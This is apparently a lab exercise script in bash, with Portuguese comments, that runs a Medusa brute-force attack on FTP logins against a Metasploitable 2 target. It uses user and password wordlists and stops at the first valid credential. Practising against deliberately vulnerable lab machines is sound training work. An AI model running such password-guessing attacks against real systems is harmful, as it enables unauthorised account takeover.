#!/usr/bin/env bash
# Cenário 1: força bruta FTP com Medusa — somente no laboratório
set -euo pipefail
: "${TARGET:?Defina TARGET com o IP do Metasploitable 2}"
medusa -h "$TARGET" -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f
